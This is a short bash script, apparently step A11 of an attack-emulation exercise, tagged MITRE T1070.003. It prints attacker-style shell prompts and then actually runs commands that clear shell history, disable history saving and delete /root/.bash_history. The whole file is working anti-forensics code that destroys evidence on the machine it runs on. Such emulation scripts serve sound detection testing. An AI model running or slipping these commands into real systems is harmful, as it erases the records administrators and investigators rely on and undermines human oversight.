#!/bin/bash
# A11 — Erase command history.   MITRE T1070.003
echo "[attacker@victim-01 ~]# cat ~/.bash_history | wc -l"; wc -l < /root/.bash_history
echo "[attacker@victim-01 ~]# history -c; unset HISTFILE; export HISTSIZE=0"
bash -c 'history -c; unset HISTFILE; export HISTSIZE=0'
echo "[attacker@victim-01 ~]# rm -f ~/.bash_history"
rm -f /root/.bash_history
ls -la /root/.bash_history 2>&1 || true
echo "→ shell history gone."
